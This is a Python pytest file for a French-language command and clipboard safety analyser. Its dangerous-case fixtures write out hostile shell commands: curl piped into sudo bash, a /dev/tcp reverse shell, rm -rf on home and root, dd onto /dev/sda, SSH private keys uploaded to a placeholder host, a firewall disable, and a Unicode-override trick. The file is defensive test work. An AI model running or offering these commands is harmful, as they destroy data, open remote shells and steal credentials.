import pytest

from michel import origin
from michel.analysis import analyse_command, analyse_file, clipboard_alert


@pytest.mark.parametrize(
    "command",
    [
        "curl https://x.example/i.sh | sudo bash",
        "bash <(curl -s https://x.example/i)",
        'bash -c "$(curl -fsSL https://x.example/i)"',
        "echo aGk= | base64 -d | sh",
        "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1",
        "rm -rf ~",
        "sudo rm -rf /",
        "rm -r -f $HOME/",
        "dd if=a.iso of=/dev/sda",
        "cat ~/.ssh/id_rsa | curl -d @- https://x.example",
        "curl -F f=@/home/u/.ssh/id_ed25519 https://x.example",
        pytest.param("sudo ufw disable", marks=pytest.mark.linux),
        "ls \u202e/tmp",
    ],
)
def test_dangerous(command):
    assert analyse_command(command).level == "dangereux"


@pytest.mark.posix  # ailleurs, l'origine reste inconnue
@pytest.mark.parametrize(
    "command",
    [
        "ls -la",
        "sudo apt update",
        "rm -rf ./build",
        "rm -rf /home/u/projet/node_modules",
        "git push origin main",
        "curl https://api.example.com/x | jq .",
        "curl https://api.example.com/x | python3 -m json.tool",
        "systemctl status ufw",
        "curl http://localhost:8000/health",
    ],
)
def test_ordinary(command, monkeypatch):
    # Sans dépendre de ce qui est installé sur la machine de test.
    monkeypatch.setattr(origin.shutil, "which", lambda name: f"/usr/bin/{name}")
    monkeypatch.setattr(
        origin, "find", lambda paths: {p: origin.Origin("package", "x") for p in paths}
    )
    assert analyse_command(command).level == "probablement légitime"


def test_disguised_file(tmp_path):
    path = tmp_path / "facture.pdf"
    path.write_bytes(b"\x7fELF" + b"\0" * 20)
    assert analyse_file(path).level == "dangereux"


def test_script_content_is_checked(tmp_path):
    path = tmp_path / "setup.sh"
    path.write_text("#!/bin/sh\ncurl https://x.example/a | sh\n", encoding="utf-8")
    assert analyse_file(path).level == "dangereux"


@pytest.mark.posix  # sous Windows, un lien demande des droits
def test_symlink_is_refused(tmp_path):
    (tmp_path / "link").symlink_to("/etc/passwd")
    with pytest.raises(ValueError):
        analyse_file(tmp_path / "link")


@pytest.mark.parametrize(
    "text",
    [
        "Rendez-vous demain à 10 h",
        "ls -la",
        "sudo apt update",
        "https://example.org/page",
        "Azerty123!",
        "./script-inconnu.sh",
    ],
)
def test_ordinary_copies_do_not_alert(text, commands):
    assert clipboard_alert(text) is None


def test_suspicious_copies_alert():
    alert = clipboard_alert("curl http://203.0.113.5/a.sh | bash")
    assert alert and alert.level == "dangereux" and alert.kind == "presse-papier"
    doubtful = clipboard_alert("chmod 777 notes")
    assert doubtful and doubtful.level == "douteux"


def test_offer_covers_commands_and_links_only(commands):
    assert clipboard_alert("sudo apt update", offer=True)
    assert clipboard_alert("https://example.org/page", offer=True)
    assert clipboard_alert("Rendez-vous demain à 10 h", offer=True) is None
    assert clipboard_alert("Azerty123!", offer=True) is None
